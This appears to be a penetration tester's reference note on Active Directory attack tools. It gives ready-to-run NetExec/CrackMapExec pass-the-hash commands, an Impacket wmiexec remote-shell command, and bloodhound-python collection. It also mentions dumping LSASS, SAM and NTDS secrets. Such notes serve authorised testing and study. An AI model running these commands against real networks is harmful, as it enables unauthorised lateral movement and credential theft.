---
tags:
  - active-directory
  - tools
  - impacket
  - enumeration
---
# Tools - NetExec & Impacket wmiexec

## NetExec (replaces deprecated CrackMapExec)
Universal AD/SMB scanner for spraying credentials, checking shares, executing commands, and dumping secrets across subnets.

```bash
# Enumerate shares with an NT hash (NetExec - modern standard)
netexec smb 10.10.0.0/24 -u Administrator -H 'NT_HASH' --shares

# Legacy CrackMapExec syntax (empty hash check on DC1$)
crackmapexec smb 10.10.0.36 -u 'DC1$' -H 'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0' --shares
```
- `[+]` in green indicates valid credentials.
- Supports `-u user -p pass`, `-H hash`, `--shares`, `-x 'cmd'`, and dumping LSASS/SAM/NTDS.

## Impacket `wmiexec.py`
Opens a quieter, semi-interactive command shell on a remote Windows host over **WMI** (requires admin privileges).

```bash
wmiexec.py -hashes LM_HASH:NT_HASH 'domain.local/Administrator@TARGET_IP'
```

## `bloodhound-python` (with Hashes)
```bash
bloodhound-python -u 'DC1$' --hashes 'LM_HASH:NT_HASH' -d 'domain.local' -dc 'DC1.domain.local' -c All --zip
```

## Related
- [[Quick Enumeration & Exploitation Commands]]
- [[Active Directory - DC Compromise & ZeroLogon (CVE-2020-1472)]]
- [[Pass-the-Hash (PtH)]]